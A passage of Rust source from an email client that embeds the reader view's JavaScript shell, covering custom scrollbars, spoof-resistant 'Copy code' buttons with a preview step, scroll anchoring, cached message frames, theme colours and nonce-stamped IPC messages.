// (over and out: Servo sends no enter or leave to an element reached from a frame or left for one)
b.t.addEventListener('mouseover',function(){b.hot=true;hbLook(b)});b.t.addEventListener('mouseout',function(){b.hot=false;hbLook(b)});
// the thumb is dragged; a press beside it scrolls by a view, less a little, towards the pointer
b.s.addEventListener('mousedown',function(e){e.preventDefault();var f=cur;if(e.button!==0||!f)return;try{var a=hbAt(f,v),l=a.room*a.p/a.max,x=v?e.clientY:e.clientX;
if(x>=a.n)return;if(x<l||x>=l+a.len){hbTo(f,v,a,a.p+(x<l?-1:1)*Math.max(a.n*.875,a.n-40));return}
// (the cover goes last in the body, above the Copy code buttons and the link bubble, which share its
// z-index; buttons made during a drag end it: codeClear)
hbDrag={f:f,b:b,x:x,p:a.p};document.body.appendChild(hbCover);hbCover.style.display='block';hbLook(b)}catch(x){}});
// the wheel over the bar scrolls the message (up and down in a conversation is the reader's: wh)
b.s.addEventListener('wheel',function(e){var f=cur;if(e.defaultPrevented||!f)return;e.preventDefault();var k=wheelPx(e);
try{f.contentWindow.scrollBy({left:e.deltaX*k,top:conv?0:e.deltaY*k,behavior:'instant'})}catch(x){}},{passive:false});
b.s.appendChild(b.t);document.body.appendChild(b.s);return b}
function hbBuild(){hb=[hbMake(0),hbMake(1)];
// over the whole view during a drag: the moves come here, not to the message under the pointer
// (Servo hands the pointer to the frame under an element unless that element is a scrolling one)
hbCover=document.createElement('div');hbCover.style.cssText='all:initial;position:fixed;left:0;top:0;right:0;bottom:0;display:none;overflow:auto;cursor:default;z-index:2147483647';
hbCover.addEventListener('mousemove',function(e){var g=hbDrag;if(!g||g.f!==cur||!(e.buttons&1)){hbEnd();return}
try{var a=hbAt(g.f,g.b.v);if(a.room>0)hbTo(g.f,g.b.v,a,g.p+((g.b.v?e.clientY:e.clientX)-g.x)*a.max/a.room)}catch(x){}});
hbCover.addEventListener('mouseout',hbEnd);
// (let go before the cover was drawn, the button-up is the thumb's)
document.addEventListener('mouseup',hbEnd,true);document.body.appendChild(hbCover)}
// the bars as the page on screen stands now (`show`: the page is about to come into view)
function hbPlace(show){if(!hbRGB)return;var f=cur;if(!f||!show&&f.style.visibility==='hidden'){hbHide();return}
try{if(hbFit(f)&&f._m)f._m(false);if(!f._hb&&!f._vb){hbHide();return}if(!hb)hbBuild();
hb.forEach(function(b){if(!(b.v?f._vb:f._hb)){if(hbDrag&&hbDrag.b===b)hbEnd();b.hot=false;b.s.style.display='none';return}
var a=hbAt(f,b.v),at=Math.round(a.room*a.p/a.max)+'px';b.dark=darkBg(f._bg);b.s.style.backgroundColor=f._bg;
if(b.v){b.t.style.height=a.len+'px';b.t.style.top=at}else{b.s.style.right=f._vb?HB+'px':'0';b.t.style.width=a.len+'px';b.t.style.left=at}
hbLook(b);b.s.style.display='block'})}catch(e){hbHide()}}
// "Copy code" over each <pre><code> of the page on screen (at most 80). The buttons are drawn in
// the shell's own document, above the frame, so no style of the message reaches them: a message
// cannot hide one, stretch it over the page or move it off its block. At the click the button is
// checked again (a trusted click, as drawn: a small box at the top right of its block), and the
// code element's whole text is posted: its textContent (every text node, hidden or not, in
// document order; a <br> as a line break), not what renders. Nothing is copied here: the app shows
// that exact text in its own preview, with tabs, blank runs and invisible characters marked, and
// only Copy there writes the clipboard (v32-copycode, "Preview, then Copy": no style of the
// message is judged any more).
var cbox=null,qs1=EP.querySelector,CODE_MAX=131072,sheeted=new WeakSet(),ownSheets=new WeakSet(),
sTC=Object.getOwnPropertyDescriptor(Node.prototype,'textContent').set,gNV=Object.getOwnPropertyDescriptor(Node.prototype,'nodeValue').get,
gConn=Object.getOwnPropertyDescriptor(Node.prototype,'isConnected').get,gOD=Object.getOwnPropertyDescriptor(Node.prototype,'ownerDocument').get,
mkTW=DP.createTreeWalker,twNext=TreeWalker.prototype.nextNode,
mkRng=DP.createRange,rSS=Range.prototype.setStart,rSE=Range.prototype.setEnd,rGCR=Range.prototype.getClientRects,rGBR=Range.prototype.getBoundingClientRect,
gSel=window.getSelection,gCol=Object.getOwnPropertyDescriptor(Selection.prototype,'isCollapsed').get;
// tell the app the user scrolled, clicked, selected or focused the message (throttled)
function noteEng(f){if(!f||cur!==f)return;var now=Date.now();if(now-(f._et||0)>150){f._et=now;post('engaged:'+f._s)}}
// reading place anchor: the first character whose line starts at or below the top of the view,
// restored after width changes so the line stays at the top when text rewraps
function lineTop(d,n,off){try{var v=gNV.call(n),r=mkRng.call(d);rSS.call(r,n,off);rSE.call(r,n,Math.min(off+1,v.length));var rs=rGCR.call(r);
if(!rs.length&&off>0){rSE.call(r,n,off);rSS.call(r,n,off-1);rs=rGCR.call(r)}return rs.length?rs[0].top:null}catch(e){return null}}
function capAnch(d){try{var de=gDE.call(d),b=gBody.call(d),st=conv?atY:(gST.call(de)||(b?gST.call(b):0)||0);if(st<=1||!b)return null;
var w=mkTW.call(d,b,4),n,cnt=0;
while(cnt++<5000&&(n=twNext.call(w))){var pe=gPE.call(n);if(!pe)continue;var tn=gTN.call(pe);
if(tn==='STYLE'||tn==='SCRIPT'||tn==='NOSCRIPT'||tn==='TITLE'||tn==='HEAD')continue;
var v=gNV.call(n);if(!v||!/\S/.test(v))continue;
var r=mkRng.call(d);rSS.call(r,n,0);rSE.call(r,n,v.length);var br=rGBR.call(r);
if(br.height<=0||br.bottom<=1)continue;
var lo=0,hi=v.length-1,best=0;
while(lo<=hi){var mid=(lo+hi)>>1,t=lineTop(d,n,mid);if(t===null||t<-1){lo=mid+1;best=mid+1}else{best=mid;hi=mid-1}}
best=Math.min(best,v.length-1);var top=lineTop(d,n,best);
if(top!==null)return {n:n,o:best,g:top}}
var im=qsa.call(d,'img');for(var i=0;i<im.length&&i<300;i++){var ir=gBCR.call(im[i]);if(ir.height>0&&ir.bottom>1)return {el:im[i],g:ir.top}}
return null}catch(e){return null}}
function restAnch(f){try{var a=f&&f._anch;if(!a)return;var d=f.contentDocument,t=null;
if(a.el){if(!gConn.call(a.el))return;t=gBCR.call(a.el).top}
else if(a.n){if(!gConn.call(a.n))return;t=lineTop(d,a.n,a.o)}
if(t===null)return;var de=gDE.call(d),b=gBody.call(d),st=gST.call(de)||(b?gST.call(b):0)||0,sl=gSL.call(de)||(b?gSL.call(b):0)||0,want=Math.max(0,Math.round(st+t-a.g));
if(conv){f._keepAnch=1;post('anchor:'+f._s+':'+want)}else{f._exp=want;f.contentWindow.scrollTo(sl,want)}}catch(e){}}
function checkW(f){if(cur!==f)return;try{var w=gView.call(f.contentDocument),nw=w.innerWidth;if(f._w&&nw&&nw!==f._w&&f._anch){f._w=nw;restAnch(f)}else if(nw){f._w=nw}}catch(x){}}
// the shell's own rule in the page: code reads left to right, in a right-to-left mail too
function codeSheet(d){try{if(sheeted.has(d))return;sheeted.add(d);var s=mkEl.call(d,'style');ownSheets.add(s);sTC.call(s,'pre,pre code{direction:ltr!important;unicode-bidi:isolate!important}');addC.call(gDE.call(d),s)}catch(e){}}
// the code element's text as textContent has it (a <br> as a line break); null past CODE_MAX
// Unicode scalar values (too long to post: refused, "size"). A surrogate pair counts once,
// even when its two units straddle adjacent text nodes.
function codeText(code){try{var w=mkTW.call(gOD.call(code),code,5),out=[],len=0,n,high=false;
while((n=twNext.call(w))){var t=gNT.call(n);if(t===3){var v=gNV.call(n);out.push(v);
for(var i=0;i<v.length;i++){var u=v.charCodeAt(i);if(!(high&&u>=0xdc00&&u<=0xdfff)&&++len>CODE_MAX)return null;high=u>=0xd800&&u<=0xdbff}
}else if(t===1&&gTN.call(n)==='BR'){out.push('\n');high=false;if(++len>CODE_MAX)return null}}
return out.join('')}catch(e){return null}}
// the block has a box on screen to put a button on
function blockShows(pre){try{if(!gConn.call(pre)||gCS(pre).visibility!=='visible')return false;var r=gBCR.call(pre);return r.width>0&&r.height>0}catch(e){return false}}
function codeClear(){hbHide();if(cbox){cbox.remove();cbox=null}}
function codeStyle(dark){return 'all:initial;position:fixed;display:block;box-sizing:border-box;height:20px;padding:0 6px;margin:0;border-radius:4px;font:11px/18px system-ui,sans-serif;cursor:pointer;white-space:nowrap;opacity:1;visibility:visible;pointer-events:auto;'+
(dark?'background:#2b2522;color:#f3ece6;border:1px solid rgba(255,255,255,.28)':'background:#ffffff;color:#20160d;border:1px solid rgba(0,0,0,.22)')}
function darkBg(bg){var m=/^#([0-9a-f]{2})([0-9a-f]{2})([0-9a-f]{2})/i.exec(bg||'');if(!m)return false;return (parseInt(m[1],16)*299+parseInt(m[2],16)*587+parseInt(m[3],16)*114)/1000<128}
function codeBuild(){codeClear();hbPlace(true);var f=cur,d=null;if(!f)return;try{d=f.contentDocument}catch(e){}if(!d)return;codeSheet(d);
var pres=qsa.call(d,'pre'),list=[];for(var i=0;i<pres.length&&list.length<80;i++){var c=qs1.call(pres[i],'code');if(c)list.push([pres[i],c])}
if(!list.length)return;var st=codeStyle(darkBg(f._bg));
cbox=document.createElement('div');cbox.style.cssText='all:initial;position:fixed;left:0;top:0;width:0;height:0;overflow:visible;z-index:2147483647';
// the wheel over a button scrolls the message under it (in a conversation the reader takes it: wh)
cbox.addEventListener('wheel',function(e){if(conv)return;e.preventDefault();var k=frameRO?wheelPx(e):1;try{f.contentWindow.scrollBy(e.deltaX*k,e.deltaY*k)}catch(x){}},{passive:false});
for(var j=0;j<list.length;j++)(function(pre,code){var b=document.createElement('button');b.type='button';b.textContent='Copy code';b.style.cssText=st;b._pre=pre;b._code=code;b._f=f;
b.setAttribute('aria-label','Copy code: preview the text first');
// (Servo hands the pointer to the frame under an element unless that element is a scrolling one:
// a clear one inside the button takes it)
if(frameRO){var g=document.createElement('div');g.style.cssText='all:initial;position:absolute;left:0;top:0;width:100%;height:100%;overflow:auto;cursor:pointer';b.appendChild(g)}
b.addEventListener('click',function(e){e.preventDefault();e.stopPropagation();if(!e.isTrusted||cur!==f||!cbox||b.parentNode!==cbox||!codeOk(b))return;
var t=codeText(code);if(t===null)post('code:'+JSON.stringify([f._s,'','size']));else post('code:'+JSON.stringify([f._s,t]))});cbox.appendChild(b)})(list[j][0],list[j][1]);
document.body.appendChild(cbox);codePlace()}
// each button at the top right of its block while the block is on screen and wide enough (on a
// block shorter than the button, it hangs from the block's top edge)
function codePlace(){if(!cbox)return;var vw=window.innerWidth-(cur&&cur._vb?HB:0),vh=window.innerHeight-(cur&&cur._hb?HB:0),bs=cbox.children;
for(var i=0;i<bs.length;i++){var b=bs[i],pre=b._pre,r=null;try{if(b._f===cur&&blockShows(pre))r=gBCR.call(pre)}catch(e){}
if(!r||r.bottom<=0||r.top>=vh||r.right<=0||r.left>=vw){b.style.display='none';continue}
b.style.display='block';var w=b.offsetWidth,h=b.offsetHeight;if(r.width<w+8||r.height<8){b.style.display='none';continue}
var y=r.height>=h+6?Math.max(Math.min(Math.max(r.top,0)+3,r.bottom-h-3),r.top+3):r.top+Math.min(2,(r.height-1)/2);
if(cur&&cur._hb&&y+h>vh){b.style.display='none';continue}
b.style.left=Math.round(Math.min(r.right,vw)-w-4)+'px';b.style.top=Math.round(y)+'px'}}
// at the click: the button is as the shell drew it, a small box at the top right of its block
// (inside it, or hanging from its top edge when the block is shorter than the button)
function codeOk(b){try{codePlace();var cs=gCS(b),pcs=gCS(cbox);if(cs.display==='none'||cs.visibility!=='visible'||cs.opacity!=='1'||pcs.opacity!=='1'||pcs.visibility!=='visible'||cs.position!=='fixed')return false;
var r=b.getBoundingClientRect(),p=gBCR.call(b._pre);if(r.width<20||r.width>140||r.height<14||r.height>26)return false;
return r.left>=p.left&&r.right<=p.right&&r.top>=p.top&&r.top<p.bottom&&(r.bottom<=p.bottom||p.height<r.height+6)&&blockShows(b._pre)}catch(e){return false}}
addEventListener('resize',function(){if(cbox)requestAnimationFrame(codePlace);relayout(cur,4)});
// Servo lays a frame's document out (and draws it) again only when something asks for its layout:
// a kept page swapped in, at another width or not, would show its old picture (cut off, or the
// message before) until the measure half a second later. Its layout is asked for over the next
// frames instead, after a swap and after the view changes size.
// Where frames are not kept once shown (Servo, `keepShown`), the frame's place in the shell is
// also drawn again each of those frames (its stacking order flips and back, ending as it was:
// `n` is even), so the picture that goes out has the frame's new drawing in it.
function relayout(f,n){if(!f||n<=0)return;requestAnimationFrame(function(){if(cur!==f)return;try{gSW.call(gDE.call(f.contentDocument))}catch(e){}
if(!keepShown)f.style.zIndex=n%2?'':'1';hbPlace();relayout(f,n-1)})}
// a conversation's page has no vertical scrollbar of its own (the reader scrolls it) and stands where at() put it
function ov(f){try{var e=gDE.call(f.contentDocument);if(conv){e.style.setProperty('overflow-y','hidden','important');vTo(f,atY)}else e.style.removeProperty('overflow-y')}catch(x){}}
// a new show: the message on screen goes from view at once (and the frames still fading out
// under it), so nothing of it shows while the next one lays out or fades in. The next one fades
// in from the page's own ground, never over the message before (fix/reader-open-flash); the
// same message shown again puts it back (`over`).
function away(bg){codeClear();tipHide();selOn=false;if(cur)cur.style.visibility='hidden';for(var i=0;i<going.length;i++)going[i].style.visibility='hidden';document.documentElement.style.background=bg}
// Pages kept for the app to show again at once (`swap`): a message switched away from, the
// neighbours of the open one made ahead (`prep`). Each is a hidden frame, laid out, under the
// number the app gave its page (`_pid`); the app says which it keeps (`keepIds`, a few) and a
// frame it does not keep goes. A frame leaving the screen is kept when the app keeps its page.
function retire(f){if(!f)return;if(keepShown&&f._pid&&keepIds.indexOf(f._pid)>=0&&(!warm[f._pid]||warm[f._pid]===f)){f.style.transition='';f.style.zIndex='';f._keep=0;f._ready=true;
stow(f);warm[f._pid]=f}else f.remove()}
// A kept frame out of sight. WebView2 (`keepPaint`) rasterises only what it draws, and decodes a
// picture when it draws it: a hidden frame shown again would take its first frames to paint (the
// message before, then pieces of the new one). So there a kept frame is drawn, at an opacity that
// leaves no trace in 8-bit colour (0.001 of 255 rounds to nothing), above the one on screen, and
// takes no pointer, keyboard or accessibility (`inert`). Elsewhere it is hidden.
var keepPaint=false,keepShown=true;
function stow(f){if(keepPaint){f.style.visibility='visible';f.style.opacity='0.001';f.style.pointerEvents='none';f.inert=true;f.setAttribute('aria-hidden','true')}
else{f.style.visibility='hidden';f.style.opacity='0'}}
function unstow(f){f.style.pointerEvents='';f.inert=false;f.removeAttribute('aria-hidden');f.style.visibility='hidden';f.style.opacity='0'}
function trim(){for(var k in warm){if(keepIds.indexOf(+k)<0&&warm[k]!==cur&&warm[k]!==nxt){warm[k].remove();delete warm[k]}}}
// a page made ahead is ready as a shown one is (laid out, the dark pass run, its images sized or
// 350 ms past), then reports its height and width; one the app showed meanwhile reports `ready`
function prepWait(f){var t0=0;function done(){if(f._ready||!f.isConnected)return;f._ready=true;
if(f===nxt)post('ready:'+f._s+':'+pageBg(f));else{stow(f);post('prepped:'+f._pid+':'+height(f,0,true)+':'+wide(f))}}
addL.call(f,'load',function(){try{fix(f.contentDocument,f)}catch(e){}done()});
(function poll(){if(f._ready||!f.isConnected)return;var d=null;try{d=f.contentDocument}catch(e){}
if(d&&laidOut(d)){fix(d,f);if(!t0)t0=Date.now();if(imgsDone(d)||Date.now()-t0>350){requestAnimationFrame(done);return}}
requestAnimationFrame(poll)})()}
window.__bb={
 linkCheck:function(on){linkCheck=on},
 show:function(s,html,bg,sb,terms){seq=s;if(nxt){nxt.remove();nxt=null}away(bg);
var f=document.createElement('iframe');if(sb!==null)f.setAttribute('sandbox',sb);f.setAttribute('title','Message');
f.style.cssText='position:absolute;left:0;top:0;width:100%;height:100%;border:0;margin:0;visibility:hidden;opacity:0;background:'+bg;
 f._bg=bg;f._s=s;f._terms=terms||[];nxt=f;var done=false,t0=0;
function ready(){if(done||seq!==s)return;done=true;hbFit(f);post('ready:'+s+':'+pageBg(f))}
 addL.call(f,'load',function(){try{fix(f.contentDocument,f)}catch(e){}ready()});f.srcdoc=html;document.body.appendChild(f);
(function poll(){if(done||seq!==s)return;var d=null;try{d=f.contentDocument}catch(e){}
 if(d&&laidOut(d)){fix(d,f);if(!t0)t0=Date.now();if(imgsDone(d)||Date.now()-t0>350){requestAnimationFrame(ready);return}}
requestAnimationFrame(poll)})();},
reveal:function(s,fade){if(s!==seq||!nxt)return;var f=nxt;nxt=null;document.documentElement.style.background=f._bg;
f._exp=null;f._anch=null;f._keepAnch=0;try{f._w=f.contentWindow.innerWidth}catch(e){f._w=0}
if(f._keep&&cur){try{var kst=gST.call(gDE.call(cur.contentDocument));f._exp=kst;sST.call(gDE.call(f.contentDocument),kst)}catch(e){}}
tipHide();selOn=false;var old=cur;cur=f;ov(f);codeBuild();
if(fade){f.style.transition='opacity 120ms cubic-bezier(0,0,0,1)';f.style.visibility='visible';
var mine=old?[old]:[];if(old)going.push(old);requestAnimationFrame(function(){requestAnimationFrame(function(){f.style.opacity='1'})});
// each reveal removes only the frame it faded over: a quicker next reveal still has its own
// (now fading) frame underneath until its own fade is done, so nothing flashes
setTimeout(function(){for(var i=0;i<mine.length;i++){var g=mine[i],k=going.indexOf(g);if(k>=0)going.splice(k,1);if(g!==cur&&g!==nxt)retire(g)}},180)}
else{f.style.opacity='1';f.style.visibility='visible';if(old)retire(old)}
// (posted once the frame that shows it has been drawn, at the next frame's start: a page held
// out of view, `Shell::page_held`, comes back on it and must not bring the picture before along)
watch(f,s);requestAnimationFrame(function(){requestAnimationFrame(function(){post('revealed:'+s)})})},
card:function(){card=true},
conv:function(on){var was=conv;conv=!!on;if(!conv)atY=0;hbSoon();if(cur){ov(cur);if(was&&!conv)try{cur.contentWindow.scrollTo(0,0)}catch(e){}}},
at:function(y,keep){tipHide();atY=y;if(!cur||!conv)return;try{vTo(cur,y)}catch(e){}
var f=cur;if(keep){f._keepAnch=1;f._af=0}else{f._keepAnch=0;if(y<=1){f._anch=null}else{if(!f._anch)f._anch=capAnch(f.contentDocument);if(!f._af){f._af=1;requestAnimationFrame(function(){f._af=0;if(cur===f&&conv&&!f._keepAnch)f._anch=capAnch(f.contentDocument)})}}}if(cbox)codePlace()},
keep:function(){if(nxt)nxt._keep=1;window.__bb.over()},
// a page made ahead, hidden, under the app's number `pid` (nothing of it shows until `swap`)
prep:function(pid,html,bg,sb,terms){if(warm[pid])return;var f=document.createElement('iframe');if(sb!==null)f.setAttribute('sandbox',sb);f.setAttribute('title','Message');
f.style.cssText='position:absolute;left:0;top:0;width:100%;height:100%;border:0;margin:0;visibility:hidden;opacity:0;background:'+bg;
f._bg=bg;f._s=0;f._pid=pid;f._terms=terms||[];warm[pid]=f;f.srcdoc=html;document.body.appendChild(f);prepWait(f)},
// show `s` is the kept page `pid` (the app said to keep it, `retain`): one laid out swaps in now,
// in this task, over the message on screen (no frame of the ground between them, nothing of
// either mixed); one still laying out is shown as a new page is (the message on screen goes now,
// `away`). True when it did; no such page: `miss`, false, and the show that follows makes it.
swap:function(s,pid,bg){var f=warm[pid];
// the page is still the one on screen, hidden while another laid out (switched back before that
// one showed): it comes back
if(!f&&cur&&cur._pid===pid){seq=s;if(nxt){nxt.remove();nxt=null}cur._s=s;tipHide();cur.style.transition='';cur.style.opacity='1';window.__bb.over();ov(cur);watch(cur,s);post('ready:'+s+':'+pageBg(cur));
requestAnimationFrame(function(){requestAnimationFrame(function(){post('revealed:'+s)})});return true}
if(!f){post('miss:'+s);return false}delete warm[pid];seq=s;if(nxt){nxt.remove();nxt=null}
f._s=s;f._keep=0;nxt=f;unstow(f);try{var w=f.contentWindow;w.scrollTo(0,0);var sel=gSel.call(w);if(sel)sel.removeAllRanges()}catch(e){}
if(!f._ready){away(bg);return true}post('ready:'+s+':'+pageBg(f));window.__bb.reveal(s,false);relayout(f,4);return true},
// The kept page `pid`, laid out, goes on screen now, ahead of the app's own part of the reader
// (its header): `fronted:pid:1` once a frame with it has been drawn, and the app then shows the
// message whole (its show finds the page on screen, `swap`). `fronted:pid:0`: not kept, not laid
// out, or another page is on its way: nothing changed.
front:function(pid){var f=warm[pid];if(!f||!f._ready||nxt){post('fronted:'+pid+':0');return}
delete warm[pid];f._keep=0;unstow(f);try{var w=f.contentWindow;w.scrollTo(0,0);var sel=gSel.call(w);if(sel)sel.removeAllRanges()}catch(e){}
document.documentElement.style.background=f._bg;f._exp=null;f._anch=null;f._keepAnch=0;try{f._w=f.contentWindow.innerWidth}catch(e){f._w=0}
tipHide();codeClear();selOn=false;var old=cur;cur=f;ov(f);codeBuild();f.style.transition='';f.style.opacity='1';f.style.visibility='visible';if(old)retire(old);relayout(f,4);
// (three frames: the second's callbacks run before the compositor has shown the first frame
// with the page; measured, two let the window's header show over the page before in a frame)
requestAnimationFrame(function(){requestAnimationFrame(function(){requestAnimationFrame(function(){post('fronted:'+pid+':1')})})})},
// A frame drawn anew (Servo: the window waits for one after `fronted`): the page on screen's opacity
// moves by a step no colour shows (1 and 0.9999 round to the same 8-bit value).
repaint:function(){var f=cur;if(f)f.style.opacity=f.style.opacity==='0.9999'?'1':'0.9999'},
// The page put on screen ahead of the header (`front`, page `pid`) goes back: the open message's
// kept frame `old` comes back on screen, unchanged (its scroll too), and the other is kept if the
// app keeps it. No such frame: `unfronted:0`, and the app makes the open message's page again.
unfront:function(pid,old){var o=warm[old],f=cur;if(!f||f._pid!==pid||!o){post('unfronted:0');return}
delete warm[old];unstow(o);document.documentElement.style.background=o._bg;tipHide();codeClear();selOn=false;cur=o;ov(o);codeBuild();
o.style.transition='';o.style.opacity='1';o.style.visibility='visible';retire(f);relayout(o,4);watch(o,o._s)},
// the page of the show just made is the app's page `pid` (kept once it leaves, if the app keeps it)
tag:function(pid){if(nxt)nxt._pid=pid},
// the pages the app keeps (`warm.rs`); any other kept frame goes
retain:function(keep){keepIds=keep||[];trim()},
keepPaint:function(on){keepPaint=!!on},
// Servo does not draw again a frame that showed, was hidden and shows again (it keeps the old
// picture until something else makes it draw): there a message left is not kept, only pages made
// ahead are
keepShown:function(on){keepShown=!!on},
// the same message shown again (images allowed, new colours, a conversation's fill): the frame on
// screen comes back under the new one, which fades in over it (`away` took it from view)
away:function(bg){if(nxt){nxt.remove();nxt=null}away(bg)},
over:function(){if(!cur)return;cur.style.visibility='visible';document.documentElement.style.background=cur._bg;codeBuild()},
// the frame on screen (its show number is `_s`): the body menu's script reads it
cur:function(){return cur},
cancel:function(s){seq=s;if(nxt){nxt.remove();nxt=null}},
dim:function(on){if(cur)cur.style.opacity=on?'0.4':'';if(cbox)cbox.style.visibility=on?'hidden':'';if(hb)hb.forEach(function(b){b.s.style.opacity=on?'0.4':''})},
// tests and probes: where each Copy code button is and the text it would post (nothing is posted)
codes:function(){var v=[];if(!cbox)return v;codePlace();for(var i=0;i<cbox.children.length;i++){var b=cbox.children[i],r=b.getBoundingClientRect();
v.push({shown:gCS(b).display!=='none',ok:gCS(b).display!=='none'&&codeOk(b),x:r.left,y:r.top,w:r.width,h:r.height,text:codeText(b._code)})}return v},
// the Files preview: Left / Right go back to the app (previous / next file), scroll keys sent from it
arrows:function(on){arrows=!!on},
scroll:function(k){if(!cur)return;try{var w=cur.contentWindow,h=Math.max(40,w.innerHeight-40);
if(k==='Home')w.scrollTo(0,0);else if(k==='End')w.scrollTo(0,1e9);else w.scrollBy(0,k==='Up'?-40:k==='Down'?40:k==='PageUp'?-h:h)}catch(e){}},
blank:function(bg){seq++;codeClear();tipHide();selOn=false;if(nxt){nxt.remove();nxt=null}if(cur){cur.remove();cur=null}for(var i=0;i<going.length;i++)going[i].remove();going=[];for(var k in warm)warm[k].remove();warm={};keepIds=[];document.documentElement.style.background=bg},
clear:function(bg){if(kept){kept.remove();kept=null}this.blank(bg)},
// the Files preview takes the view: the reader's page is kept aside, hidden (its scroll
// position too), and put back when the preview closes
park:function(){codeClear();tipHide();if(nxt){nxt.remove();nxt=null}if(kept){kept.remove();kept=null}for(var i=0;i<going.length;i++)going[i].remove();going=[];if(cur){cur.style.visibility='hidden';kept=cur;cur=null}},
unpark:function(s,bg){seq=s;if(nxt){nxt.remove();nxt=null}if(cur){cur.remove();cur=null}
if(kept){cur=kept;kept=null;cur.style.visibility='visible';bg=cur._bg}document.documentElement.style.background=bg;codeBuild();
requestAnimationFrame(function(){post('revealed:'+s)})}
};post('shell')})();"#;

/// The light page colour (tokens.css --page, light): under a mail shown light.
pub const LIGHT_PAGE: &str = "#fbfbfb";

thread_local! { static LIGHT_PAGE_NOW: std::cell::RefCell<String> = std::cell::RefCell::new(LIGHT_PAGE.into()); }

thread_local! { static CONV_BG: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) }; }

/// In a conversation (v29-thread) a message's page sits in a card: a page that takes the reader's
/// colour takes the card's fill instead (`Some`), so no darker box shows inside the card. True
/// when it changed.
pub fn set_conv_bg(hex: Option<String>) -> bool { CONV_BG.with(|c| { let ch = *c.borrow() != hex; if ch { *c.borrow_mut() = hex; } ch }) }

fn conv_bg() -> Option<String> { CONV_BG.with(|c| c.borrow().clone()) }

/// `f` run with the card colour `hex` (None: a message on its own), the one before put back.
pub fn with_conv_bg<R>(hex: Option<String>, f: impl FnOnce() -> R) -> R {
    let was = CONV_BG.with(|c| c.replace(hex));
    let out = f();
    CONV_BG.with(|c| *c.borrow_mut() = was);
    out
}

/// The page colour of the light theme in use (Light, Warm and Cool differ); true when it changed.
pub fn set_light_page(hex: &str) -> bool { LIGHT_PAGE_NOW.with(|p| { let ch = *p.borrow() != hex; if ch { *p.borrow_mut() = hex.to_string(); } ch }) }

/// The light page colour now: under a mail shown light.
pub fn light_page() -> String {
    // (a light mail in the dark app keeps the light page: the card's fill is dark then)
    if !crate::DARK.with(|d| d.get()) { if let Some(c) = conv_bg() { return c; } }
    LIGHT_PAGE_NOW.with(|p| p.borrow().clone())
}

/// The reader's background in the current theme: the page colour (`pal.page`, tokens.css --page),
/// so a mail's body sits on the same colour as the reader's header around it.
pub fn reader_bg() -> String {
    if crate::DARK.with(|d| d.get()) { conv_bg().unwrap_or_else(|| "#202020".into()) } else { light_page() }
}

/// The CSS that draws a message page's scrollbar as the window draws its own (`kit::scroll`):
/// no arrow buttons, a 12 px strip, a 3 px thumb 3 px in from the edge at rest and an 8 px one
/// under the pointer, in the palette's thumb colour. The window's bar fades between the two; the
/// page's changes at once. (No `scrollbar-width` or `scrollbar-color`: Chromium ignores the
/// `::-webkit-scrollbar` rules on a page that sets either.)
pub fn scrollbar_css(dark: bool) -> String {
    let pal = if dark { mdshared_ui::theme::DARK } else { mdshared_ui::theme::LIGHT };
    let [r, g, b] = pal.thumb;
    format!("::-webkit-scrollbar{{width:12px;height:12px;background:transparent}}::-webkit-scrollbar-button{{display:none;width:0;height:0}}::-webkit-scrollbar-corner{{background:transparent}}::-webkit-scrollbar-track{{background:transparent}}::-webkit-scrollbar-thumb{{background-color:rgba({r},{g},{b},.55);background-clip:padding-box;border:solid transparent;border-width:0 3px 0 6px;border-radius:6px;min-height:28px}}::-webkit-scrollbar-thumb:horizontal{{border-width:6px 0 3px 0;min-width:28px}}::-webkit-scrollbar-thumb:hover,::-webkit-scrollbar-thumb:active{{background-color:rgba({r},{g},{b},.85);border-width:0 3px 0 1px}}::-webkit-scrollbar-thumb:horizontal:hover,::-webkit-scrollbar-thumb:horizontal:active{{border-width:1px 0 3px 0}}")
}

/// Chromium (WebView2) resolves the host names of a page's links ahead of a click unless the page
/// turns it off; the shell and every message or file page do (main.rs csp_with).
pub const NO_DNS_PREFETCH: &str = "<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">";

pub fn shell_html() -> String {
    // the shell's own policy is the most a message may get; each message frame narrows it with
    // its own (images blocked unless allowed, only our accessibility script by its hash)
    // WKWebView denies all external navigation. Route real link clicks from the
    // trusted shell, the same way Windows conversation cards identify their pages.
    #[cfg(target_os = "macos")]
    let shell_js = SHELL_JS.replacen("card=false", "card=true", 1);
    #[cfg(not(target_os = "macos"))]
    let shell_js = SHELL_JS;
    shell_page(&shell_js, crate::ui::body_menu::JS)
}

/// How the shell's scripts post to the app; [`gtk_shell_html`] stamps it in each of them.
#[cfg(any(test, all(target_os = "linux", feature = "linux-web"), feature = "servo-reader"))]
const PLAIN_POST: &str = "function post(m){try{window.ipc.postMessage(m)}catch(e){}}";

#[cfg(any(all(target_os = "linux", feature = "linux-web"), feature = "servo-reader"))]
pub(crate) fn gtk_shell_html(nonce: &str) -> String {
    let js = SHELL_JS.replacen("card=false", "card=true", 1);
    shell_page(&stamp_post(&js, nonce), &stamp_post(crate::ui::body_menu::JS, nonce))
}

#[cfg(feature = "servo-reader")]
pub(crate) fn servo_shell_html(nonce: &str, card: bool) -> String {
    let thumb = |p: mdshared_ui::theme::Palette| { let [r, g, b] = p.thumb; format!("{r},{g},{b}") };
    // Servo paints no scrollbars: the shell draws them (`hbRGB`)
    let thumbs = serde_json::json!([thumb(mdshared_ui::theme::LIGHT), thumb(mdshared_ui::theme::DARK)]);
    let html = gtk_shell_html(nonce).replacen("frameRO=false,hbRGB=null", &format!("frameRO=true,hbRGB={thumbs}"), 1);
    if card { html.replacen("reportSelection=false", "reportSelection=true", 1) } else { html }
}

/// WebKitGTK's wry IPC callback reports the top-level URL even for senders in a frame, so the
/// app reads only messages that start with an unguessable token, kept inside each script's
/// private closure; the script removes its source before any untrusted srcdoc exists. Both
/// scripts post: the shell's and the body menu's (`ctx:`, the right-click menu). Without the
/// token in the menu's, every right-click in a message was dropped (L1).
#[cfg(any(test, all(target_os = "linux", feature = "linux-web"), feature = "servo-reader"))]
fn stamp_post(js: &str, nonce: &str) -> String {
    js.replacen(
        PLAIN_POST,
        &format!("document.currentScript.remove();function post(m){{try{{window.ipc.postMessage({}+m)}}catch(e){{}}}}", serde_json::json!(nonce)),
        1,
    )
}

fn shell_page(shell_js: &str, menu_js: &str) -> String {
    let bg = reader_bg();
    format!(
        "<!doctype html><html style=\"background:{bg}\"><head><meta charset=utf-8>{NO_DNS_PREFETCH}\
